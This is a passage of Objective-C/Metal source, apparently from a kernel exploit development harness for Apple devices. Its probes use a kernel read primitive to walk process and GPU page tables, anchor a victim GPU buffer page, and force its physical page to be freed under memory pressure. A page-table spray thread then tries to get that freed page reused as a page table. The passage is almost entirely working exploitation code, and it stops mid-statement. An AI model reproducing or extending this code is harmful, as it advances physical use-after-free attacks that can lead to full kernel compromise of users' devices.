                    if (cb.status != MTLCommandBufferStatusCompleted) { PLog(@"RAMP blit FAIL r=%d", r); break; }
                }
                [hold addObject:P];
                if (r % 2 == 1) {
                    sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
                    if (r % 4 == 3) {
                        for (int k = 0; k < 2; ++k) if (vpa[k]) { CLS_VICTIM(k, "ramp"); }
                    }
                    if (r % 16 == 15) { for (int k = 0; k < 2; ++k) if (vpa[k]) META_VICTIM(k, "ramp"); }
                    if (lvl < 22) { reached = 1; PLog(@"RAMP PRESSURE REACHED r=%d lvl=%lld held=%luMB",
                                                       r, (long long)lvl, (unsigned long)(r+1)*16); break; }
                }
            }
            PLog(@"RAMP done reached=%d held=%luMB lvl=%lld", reached,
                 (unsigned long)hold.count*16, (long long)lvl);

            // hold + dense sampling
            for (int t = 0; t < 60; ++t) {
                usleep(100000);
                for (int k = 0; k < 2; ++k) if (vpa[k]) {
                    if (t % 3 == 0) META_VICTIM(k, "hold");
                    CLS_VICTIM(k, "hold");
                }
            }
            PLog(@"RELEASE");
            [hold removeAllObjects];
            for (int t = 0; t < 20; ++t) {
                usleep(200000);
                for (int k = 0; k < 2; ++k) if (vpa[k]) { META_VICTIM(k, "post"); CLS_VICTIM(k, "post"); }
            }
            PLog(@"VMPAGE_RETYPE28 done");
            UATWriteReport(@"vmpage_retype28.log");
            exit(0);
        }
    });
}
__attribute__((constructor(133)))
static void VmpageRetype28Ctor(void){ VmpageRetype28Entry(); }

// ============================================================================
// VMPAGE_RETYPE29: PT_LANDED detector v5 — device-rebuild retry.
//
//   RETYPE28 v1 failed on canary^1 (shader XOR); v2 failed because the GPU L2
//   table page landed at PA 0x10265128000 (+9.58GiB, outside the +9GiB alias
//   guard). The guard held (no panic) but nothing was measurable.
//
//   GPU table page placement is not stable across device creations, so this
//   probe retries: tear the device down and build a fresh one, up to N times,
//   until BOTH (a) the GPU L2 table page and (b) the leaf page sit inside the
//   guard. Nothing unsafe is ever read.
//
//   Once anchored, it samples CONTENT of the victim page through the alias,
//   classifying MAGIC / ZERO / PTE / OTHER, under sustained memory pressure.
//   Run with env VMPAGE_RETYPE29=1.
// ============================================================================
static void VmpageRetype29Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-retype29") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_RETYPE29") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_RETYPE29 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_retype29.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            uint64_t vmLo = (uint64_t)firstPnum << 14;
            uint64_t vmHi = (uint64_t)(firstPnum + count) << 14;
            PLog(@"ROOT delta=%#llx vm_pages=[%#llx,%#llx)", delta, vmLo, vmHi);

            uint64_t guard = 0x10240000000ULL;
            const char *genv = getenv("ALIAS_MAX_PA");
            if (genv) { uint64_t g=0; if (sscanf(genv,"%llx",(unsigned long long*)&g)==1 && g) guard=g; }
            PLog(@"GUARD=%#llx (+%.2fGiB)", guard, (double)(guard - 0x10000000000ULL)/1073741824.0);

            const uint64_t tm = 0x0000ffffffffc000ULL;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            uint64_t canary = 0xCAFE29292929BEEFULL;

            // TTBAT ctx snapshot BEFORE any device creation
            uint64_t preD0[64]; memset(preD0, 0, sizeof preD0);
            {
                uint64_t tb = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &tb, 8);
                for (int c = 0; c < 64; ++c) RawRead(tb + (uint64_t)c * 16, &preD0[c], 8);
                int pv = 0; for (int c = 0; c < 64; ++c) if (preD0[c] & 1) pv++;
                PLog(@"TTBAT pre snapshot valid=%d", pv);
            }

            id<MTLDevice> dev = nil; id<MTLCommandQueue> q = nil;
            id<MTLBuffer> victim = nil;
            uint64_t vPA = 0, vGVA = 0, vUVA = 0;
            int tries = 0;
            for (int attempt = 0; attempt < 24 && !vPA; ++attempt) {
                tries = attempt + 1;
                dev = MTLCreateSystemDefaultDevice();
                q = [dev newCommandQueue];
                NSError *err = nil;
                id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
                id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;

                victim = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
                if (!victim) { PLog(@"ATT%d victim alloc FAIL", attempt); break; }
                vUVA = (uint64_t)victim.contents;
                vGVA = (uint64_t)victim.gpuAddress;
                for (int i = 0; i < 2048; ++i) ((uint64_t *)victim.contents)[i] = canary;
                if (pso) {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                    [en setComputePipelineState:pso];
                    [en setBuffer:victim offset:0 atIndex:0];
                    [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
                }

                // resolve OUR ctx slot: the one whose d0 changed vs the pre-device
                // snapshot (system ctx stay static). Falls back to any valid slot.
                uint64_t TTBAT = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
                uint64_t w[128]; memset(w, 0, sizeof w);
                for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
                int slot = -1;
                for (int c = 0; c < 64; ++c)
                    if ((w[c*2] & 1) && w[c*2] != preD0[c]) { slot = c; break; }
                if (slot < 0) for (int c = 0; c < 64; ++c) if (w[c*2] & 1) slot = c;
                if (slot >= 0)
                    PLog(@"ATT%d slot=%d preD0=%016llx nowD0=%016llx", attempt, slot, preD0[slot], w[slot*2]);
                if (slot < 0) { PLog(@"ATT%d no ctx", attempt); continue; }
                uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
                uint64_t gl0=(vGVA>>36)&0x7ff, gl1=(vGVA>>25)&0x7ff, gl2=(vGVA>>14)&0x7ff;
                PLog(@"ATT%d slot=%d root=%#llx gva=%#llx uva=%#llx idx=(%llu,%llu,%llu)",
                     attempt, slot, gpuRootPA, vGVA, vUVA, gl0, gl1, gl2);
                if (gpuRootPA >= guard) { PLog(@"ATT%d root above guard -> rebuild", attempt); dev=nil; q=nil; victim=nil; continue; }
                uint64_t groot[2048]; memset(groot,0,sizeof groot);
                if (!RawRead(gpuRootPA + delta, groot, 0x4000)) { PLog(@"ATT%d root read fail", attempt); dev=nil; q=nil; victim=nil; continue; }
                uint64_t e0 = groot[gl0];
                if ((e0&3)!=3) { PLog(@"ATT%d e0=%016llx invalid", attempt, e0); dev=nil; q=nil; victim=nil; continue; }
                uint64_t l1pa = e0 & tm;
                if (l1pa >= guard) { PLog(@"ATT%d L1=%#llx above guard -> rebuild", attempt, l1pa); dev=nil; q=nil; victim=nil; continue; }
                uint64_t l1t[2048]; memset(l1t,0,sizeof l1t);
                if (!RawRead(l1pa + delta, l1t, 0x4000)) { PLog(@"ATT%d l1 read fail", attempt); dev=nil; q=nil; victim=nil; continue; }
                uint64_t e1 = l1t[gl1];
                // a valid GPU L1 entry: both low bits set and the child PA page-aligned
                // inside vm_pages. Garbage (e.g. cross-segment delta) fails this.
                {
                    uint64_t cpa = e1 & tm;
                    if ((e1 & 3) != 3 || (cpa & 0xfff) || cpa < vmLo || cpa >= vmHi) {
                        PLog(@"ATT%d e1=%016llx REJECT (not a table entry; cpa=%#llx)", attempt, e1, cpa);
                        dev=nil; q=nil; victim=nil; continue;
                    }
                }
                uint64_t l2pa = e1 & tm;
                if (l2pa >= guard) { PLog(@"ATT%d L2=%#llx ABOVE GUARD -> rebuild", attempt, l2pa); dev=nil; q=nil; victim=nil; continue; }
                uint64_t l2t[2048]; memset(l2t,0,sizeof l2t);
                if (!RawRead(l2pa + delta, l2t, 0x4000)) { PLog(@"ATT%d l2 read fail", attempt); dev=nil; q=nil; victim=nil; continue; }
                uint64_t e2 = l2t[gl2];
                {
                    uint64_t lpa = e2 & tm;
                    if ((e2 & 3) != 3 || lpa < vmLo || lpa >= vmHi) {
                        PLog(@"ATT%d e2=%016llx REJECT (cpa=%#llx)", attempt, e2, lpa);
                        dev=nil; q=nil; victim=nil; continue;
                    }
                }
                uint64_t leaf = e2 & tm;
                if (leaf >= guard) { PLog(@"ATT%d leaf=%#llx ABOVE GUARD -> rebuild", attempt, leaf); dev=nil; q=nil; victim=nil; continue; }
                uint64_t wd = 0;
                BOOL ok = RawRead(leaf + delta, &wd, 8);
                if (!ok || (wd != canary && wd != (canary ^ 1ULL))) {
                    PLog(@"ATT%d leafcheck ok=%d word=%#llx expect=%#llx/%#llx -> rebuild",
                         attempt, ok, wd, canary, canary ^ 1ULL);
                    dev=nil; q=nil; victim=nil; continue;
                }
                vPA = leaf;
                PLog(@"ATT%d ANCHORED slot=%d root=%#llx L1=%#llx L2=%#llx leaf=%#llx word=%#llx",
                     attempt, slot, gpuRootPA, l1pa, l2pa, leaf, wd);
            }
            if (!vPA) { PLog(@"no anchored victim after %d attempts", tries); exit(7); }
            PLog(@"VICTIM userVA=%#llx gpuVA=%#llx PA=%#llx attempts=%d", vUVA, vGVA, vPA, tries);

            #define CLS29(tag) do { \
                uint64_t b8[8]; memset(b8, 0, sizeof b8); \
                BOOL ok = RawRead(vPA + delta, b8, 64); \
                int pte = 0, nz = 0; \
                for (int i2 = 0; i2 < 8; ++i2) { \
                    uint64_t v2 = b8[i2]; \
                    if (v2) nz++; \
                    uint64_t pa2 = v2 & tm; \
                    if ((v2 & 3) == 3 && pa2 >= vmLo && pa2 < vmHi) pte++; \
                } \
                const char *cls = "OTHER"; \
                if (!ok) cls = "READFAIL"; \
                else if ((b8[0] == canary || b8[0] == (canary^1ULL)) && !pte) cls = "MAGIC"; \
                else if (nz == 0) cls = "ZERO"; \
                else if (pte >= 2) cls = "PTE"; \
                PLog(@"CLS %-8s cls=%-8s ok=%d pte=%d nz=%d q0=%016llx q1=%016llx q7=%016llx", \
                     tag, cls, ok, pte, nz, b8[0], b8[1], b8[7]); \
            } while (0)

            #define META29(tag) do { \
                uint64_t pn = vPA >> 14; \
                if (pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t r8[8]; memset(r8, 0, sizeof r8); \
                    BOOL ok = RawRead(meta, r8, 64); \
                    PLog(@"META %-8s qs=%u wire=%u fl=%#x ok=%d raw5=%016llx", \
                         tag, (unsigned)((r8[5]>>16)&0xf), (unsigned)(r8[5]&0xffff), \
                         (unsigned)((r8[5]>>24)&0xff), ok, r8[5]); \
                } \
            } while (0)

            META29("t0"); CLS29("t0");
            int64_t lvl = 0; size_t lsz = sizeof lvl;
            sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
            PLog(@"LVL start=%lld", (long long)lvl);

            NSMutableArray *hold = [NSMutableArray array];
            id<MTLBuffer> src1m = [dev newBufferWithLength:(1<<20) options:MTLResourceStorageModeShared];
            memset(src1m.contents, 0x5A, 1<<20);
            int reached = 0;
            for (int r = 0; r < 400; ++r) {
                id<MTLBuffer> P = [dev newBufferWithLength:(16<<20) options:MTLResourceStorageModePrivate];
                if (!P) { PLog(@"RAMP alloc FAIL r=%d", r); break; }
                {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLBlitCommandEncoder> be = [cb blitCommandEncoder];
                    NSUInteger total = P.length, off = 0, srcLen = src1m.length;
                    while (off < total) {
                        NSUInteger chunk = MIN(srcLen, total - off);
                        [be copyFromBuffer:src1m sourceOffset:0 toBuffer:P destinationOffset:off size:chunk];
                        off += chunk;
                    }
                    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
                    if (cb.status != MTLCommandBufferStatusCompleted) { PLog(@"RAMP blit FAIL r=%d", r); break; }
                }
                [hold addObject:P];
                if (r % 2 == 1) {
                    sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
                    if (r % 4 == 3) CLS29("ramp");
                    if (r % 16 == 15) META29("ramp");
                    // stop as soon as the victim page's content is no longer our canary:
                    // that is the moment the page left our buffer, and continuing to
                    // grow pressure past it only risks jetsam.
                    {
                        uint64_t probe8[8]; memset(probe8, 0, sizeof probe8);
                        if (RawRead(vPA + delta, probe8, 64)) {
                            BOOL still = (probe8[0] == canary || probe8[0] == (canary ^ 1ULL));
                            if (!still) {
                                PLog(@"FLIP r=%d lvl=%lld held=%luMB q0=%016llx q1=%016llx -> stop ramp",
                                     r, (long long)lvl, (unsigned long)(r+1)*16, probe8[0], probe8[1]);
                                reached = 2; break;
                            }
                        }
                    }
                    if (lvl < 28) { reached = 1; PLog(@"RAMP PRESSURE REACHED r=%d lvl=%lld held=%luMB",
                                                       r, (long long)lvl, (unsigned long)(r+1)*16); break; }
                }
            }
            PLog(@"RAMP done reached=%d held=%luMB lvl=%lld", reached,
                 (unsigned long)hold.count*16, (long long)lvl);
            for (int t = 0; t < 80; ++t) {
                usleep(100000);
                if (t % 4 == 0) META29("hold");
                CLS29("hold");
            }
            PLog(@"RELEASE");
            [hold removeAllObjects];
            for (int t = 0; t < 15; ++t) {
                usleep(200000);
                META29("post"); CLS29("post");
            }
            PLog(@"VMPAGE_RETYPE29 done");
            UATWriteReport(@"vmpage_retype29.log");
            exit(0);
        }
    });
}
__attribute__((constructor(134)))
static void VmpageRetype29Ctor(void){ VmpageRetype29Entry(); }

// ============================================================================
// VMPAGE_RETYPE30: PT_LANDED detector v6 — page-table spray inside the flip window.
//
//   RETYPE29 run6 showed the victim page's content flipping to 0x5a5a... at
//   mid-ramp with qs 11->14 / wire 0->1. That signature is ambiguous between:
//     (a) our page was reclaimed and reallocated to a pressure chunk, and
//     (b) IOGPU refaulted the MTLBuffer onto a NEW page after the GMMU TLBI,
//         freeing the OLD PA which then got reused (16e's documented failure).
//   This probe disambiguates by re-walking the GPU page tables after the flip
//   and comparing the leaf PA against the anchored one.
//
//   In parallel it runs a page-table SPRAY: mmap a large anonymous region and
//   touch one page per 2MB, which forces the kernel to allocate 16KB L3 page
//   table pages for our vm_map, then unmap and repeat. The spray runs for the
//   whole experiment so that the moment a PA is freed the allocator is already
//   handing page-table pages to us. Nothing here writes kernel memory.
//
//   PT_LANDED verdict = the OLD PA (or the NEW PA) now holds PTE-shaped data
//   with >=2 entries pointing inside vm_pages.
//
//   Run with env VMPAGE_RETYPE30=1.
// ============================================================================
static volatile int g_sprayStop = 0;
static volatile long g_sprayRounds = 0;
static volatile long g_sprayTouched = 0;

static void *SprayThread30(void *arg)
{
    (void)arg;
    const size_t REGION = (size_t)2 << 30;      // 2GB virtual
    const size_t STEP   = (size_t)2 << 20;      // touch one page per 2MB
    while (!g_sprayStop) {
        void *p = mmap(NULL, REGION, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p == MAP_FAILED) { usleep(20000); continue; }
        volatile char *b = (volatile char *)p;
        long touched = 0;
        for (size_t off = 0; off < REGION; off += STEP) {
            b[off] = (char)(off >> 20);    // fault -> allocates an L3 table page
            touched++;
        }
        munmap(p, REGION);
        g_sprayTouched += touched;
        g_sprayRounds++;
        usleep(2000);
    }
    return NULL;
}

static void VmpageRetype30Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-retype30") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_RETYPE30") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_RETYPE30 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_retype30.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            uint64_t vmLo = (uint64_t)firstPnum << 14;
            uint64_t vmHi = (uint64_t)(firstPnum + count) << 14;
            PLog(@"ROOT delta=%#llx vm_pages=[%#llx,%#llx)", delta, vmLo, vmHi);

            uint64_t guard = 0x10240000000ULL;
            const char *genv = getenv("ALIAS_MAX_PA");
            if (genv) { uint64_t g=0; if (sscanf(genv,"%llx",(unsigned long long*)&g)==1 && g) guard=g; }

            const uint64_t tm = 0x0000ffffffffc000ULL;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            uint64_t canary = 0xCAFE30303030BEEFULL;

            // ---- anchor a victim inside the alias guard (retry with rebuild) ----
            uint64_t preD0[64]; memset(preD0, 0, sizeof preD0);
            {
                uint64_t tb = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &tb, 8);
                for (int c = 0; c < 64; ++c) RawRead(tb + (uint64_t)c * 16, &preD0[c], 8);
                int pv = 0; for (int c = 0; c < 64; ++c) if (preD0[c] & 1) pv++;
                PLog(@"TTBAT pre snapshot valid=%d", pv);
            }
            id<MTLDevice> dev = nil; id<MTLCommandQueue> q = nil;
            id<MTLBuffer> victim = nil;
            uint64_t vPA = 0, vGVA = 0, vUVA = 0, vL2PA = 0, vL2Idx = 0;
            for (int attempt = 0; attempt < 24 && !vPA; ++attempt) {
                dev = MTLCreateSystemDefaultDevice();
                q = [dev newCommandQueue];
                NSError *err = nil;
                id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
                id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
                victim = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
                if (!victim) { PLog(@"ATT%d alloc FAIL", attempt); break; }
                vUVA = (uint64_t)victim.contents;
                vGVA = (uint64_t)victim.gpuAddress;
                for (int i = 0; i < 2048; ++i) ((uint64_t *)victim.contents)[i] = canary;
                if (pso) {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                    [en setComputePipelineState:pso];
                    [en setBuffer:victim offset:0 atIndex:0];
                    [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
                }
                uint64_t TTBAT = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
                uint64_t w[128]; memset(w, 0, sizeof w);
                for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
                int slot = -1;
                for (int c = 0; c < 64; ++c)
                    if ((w[c*2] & 1) && w[c*2] != preD0[c]) { slot = c; break; }
                if (slot < 0) for (int c = 63; c >= 4; --c) if (w[c*2] & 1) { slot = c; break; }
                if (slot < 0) { PLog(@"ATT%d no ctx", attempt); continue; }
                uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
                uint64_t gl0=(vGVA>>36)&0x7ff, gl1=(vGVA>>25)&0x7ff, gl2=(vGVA>>14)&0x7ff;
                if (gpuRootPA >= guard) { PLog(@"ATT%d root=%#llx above guard", attempt, gpuRootPA); dev=nil; q=nil; victim=nil; continue; }
                uint64_t groot[2048]; memset(groot,0,sizeof groot);
                if (!RawRead(gpuRootPA + delta, groot, 0x4000)) { dev=nil; q=nil; victim=nil; continue; }
                uint64_t e0 = groot[gl0];
                uint64_t l1pa = e0 & tm;
                if ((e0&3)!=3 || l1pa >= guard) { PLog(@"ATT%d e0=%016llx bad", attempt, e0); dev=nil; q=nil; victim=nil; continue; }
                uint64_t l1t[2048]; memset(l1t,0,sizeof l1t);
                if (!RawRead(l1pa + delta, l1t, 0x4000)) { dev=nil; q=nil; victim=nil; continue; }
                uint64_t e1 = l1t[gl1];
                {
                    uint64_t cpa = e1 & tm;
                    if ((e1 & 3) != 3 || (cpa & 0xfff) || cpa < vmLo || cpa >= vmHi || cpa >= guard) {
                        PLog(@"ATT%d e1=%016llx REJECT", attempt, e1); dev=nil; q=nil; victim=nil; continue;
                    }
                }
                uint64_t l2pa = e1 & tm;
                uint64_t l2t[2048]; memset(l2t,0,sizeof l2t);
                if (!RawRead(l2pa + delta, l2t, 0x4000)) { dev=nil; q=nil; victim=nil; continue; }
                uint64_t e2 = l2t[gl2];
                uint64_t leaf = e2 & tm;
                if ((e2&3)!=3 || leaf < vmLo || leaf >= vmHi || leaf >= guard) {
                    PLog(@"ATT%d e2=%016llx REJECT leaf=%#llx", attempt, e2, leaf); dev=nil; q=nil; victim=nil; continue;
                }
                uint64_t wd = 0;
                BOOL ok = RawRead(leaf + delta, &wd, 8);
                if (!ok || (wd != canary && wd != (canary ^ 1ULL))) {
                    PLog(@"ATT%d leafcheck ok=%d word=%#llx", attempt, ok, wd); dev=nil; q=nil; victim=nil; continue;
                }
                vPA = leaf; vL2PA = l2pa; vL2Idx = gl2;
                PLog(@"ATT%d ANCHOR root=%#llx L1=%#llx L2=%#llx(idx=%llu) leaf=%#llx word=%#llx",
                     attempt, gpuRootPA, l1pa, l2pa, gl2, leaf, wd);
            }
            if (!vPA) { PLog(@"no anchored victim"); exit(7); }
            PLog(@"VICTIM uva=%#llx gva=%#llx PA=%#llx L2=%#llx[%llu]",
                 vUVA, vGVA, vPA, vL2PA, vL2Idx);

            // ---- re-walk helper: returns the leaf PA currently in the GPU L2 ----
            uint64_t L2PA0 = vL2PA, L2IDX0 = vL2Idx;
            #define REWALK(out) do { \
                (out) = 0; \
                uint64_t _t[2048]; memset(_t,0,sizeof _t); \
                if (L2PA0 < guard && RawRead(L2PA0 + delta, _t, 0x4000)) { \
                    uint64_t _e = _t[L2IDX0]; \
                    if ((_e & 3) == 3) (out) = _e & tm; \
                } \
            } while (0)

            // ---- spray thread ----
            pthread_t spray;
            int sprayOn = 0;
            if (getenv("SPRAY_OFF") == NULL) {
                if (pthread_create(&spray, NULL, SprayThread30, NULL) == 0) sprayOn = 1;
            }
            PLog(@"SPRAY started=%d", sprayOn);

            #define CLS30(tag, pa) do { \
                if ((pa) && (pa) < guard) { \
                    uint64_t b8[8]; memset(b8, 0, sizeof b8); \
                    BOOL ok = RawRead((pa) + delta, b8, 64); \
                    int pte = 0, nz = 0; \
                    for (int i2 = 0; i2 < 8; ++i2) { \
                        uint64_t v2 = b8[i2]; \
                        if (v2) nz++; \
                        uint64_t pa2 = v2 & tm; \
                        if ((v2 & 3) == 3 && pa2 >= vmLo && pa2 < vmHi && (pa2 & 0xfff) == 0) pte++; \
                    } \
                    const char *c2 = "OTHER"; \
                    if (!ok) c2 = "READFAIL"; \
                    else if ((b8[0] == canary || b8[0] == (canary^1ULL)) && !pte) c2 = "MAGIC"; \
                    else if (nz == 0) c2 = "ZERO"; \
                    else if (pte >= 2) c2 = "PT"; \
                    PLog(@"CLS %-9s pa=%#llx cls=%-8s ok=%d pte=%d nz=%d q0=%016llx q1=%016llx", \
                         tag, (uint64_t)(pa), c2, ok, pte, nz, b8[0], b8[1]); \
                } else { PLog(@"CLS %-9s pa=%#llx ABOVE GUARD", tag, (uint64_t)(pa)); } \
            } while (0)

            #define META30(tag, pa) do { \
                uint64_t pn = (pa) >> 14; \
                if ((pa) && pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t r8[8]; memset(r8, 0, sizeof r8); \
                    BOOL ok = RawRead(meta, r8, 64); \
                    PLog(@"META %-9s pa=%#llx qs=%u wire=%u fl=%#x ok=%d raw5=%016llx", \
                         tag, (uint64_t)(pa), (unsigned)((r8[5]>>16)&0xf), \
                         (unsigned)(r8[5]&0xffff), (unsigned)((r8[5]>>24)&0xff), ok, r8[5]); \
                } \
            } while (0)

            int64_t lvl = 0; size_t lsz = sizeof lvl;
            sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
            PLog(@"LVL start=%lld", (long long)lvl);
            META30("t0", vPA); CLS30("t0", vPA);

            NSMutableArray *hold = [NSMutableArray array];
            id<MTLBuffer> src1m = [dev newBufferWithLength:(1<<20) options:MTLResourceStorageModeShared];
            memset(src1m.contents, 0x5A, 1<<20);
            int flipped = 0, remapped = 0;
            uint64_t flippedAt = 0;
            for (int r = 0; r < 400; ++r) {
                id<MTLBuffer> P = [dev newBufferWithLength:(16<<20) options:MTLResourceStorageModePrivate];
                if (!P) { PLog(@"RAMP alloc FAIL r=%d", r); break; }
                {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLBlitCommandEncoder> be = [cb blitCommandEncoder];
                    NSUInteger total = P.length, off = 0, srcLen = src1m.length;
                    while (off < total) {
                        NSUInteger chunk = MIN(srcLen, total - off);
                        [be copyFromBuffer:src1m sourceOffset:0 toBuffer:P destinationOffset:off size:chunk];
                        off += chunk;
                    }
                    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
                    if (cb.status != MTLCommandBufferStatusCompleted) { PLog(@"RAMP blit FAIL r=%d", r); break; }
                }
                [hold addObject:P];
                if (r % 2 == 1) {
                    sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
                    uint64_t nowPA = 0; REWALK(nowPA);
                    if (nowPA && nowPA != vPA && !remapped) {
                        remapped = 1;
                        PLog(@"REMAP r=%d lvl=%lld OLD=%#llx NEW=%#llx", r, (long long)lvl, vPA, nowPA);
                        META30("remap-old", vPA); CLS30("remap-old", vPA);
                        META30("remap-new", nowPA); CLS30("remap-new", nowPA);
                    }
                    uint64_t probe8[8]; memset(probe8, 0, sizeof probe8);
                    if (RawRead(vPA + delta, probe8, 64)) {
                        BOOL still = (probe8[0] == canary || probe8[0] == (canary ^ 1ULL));
                        if (!still && !flipped) {
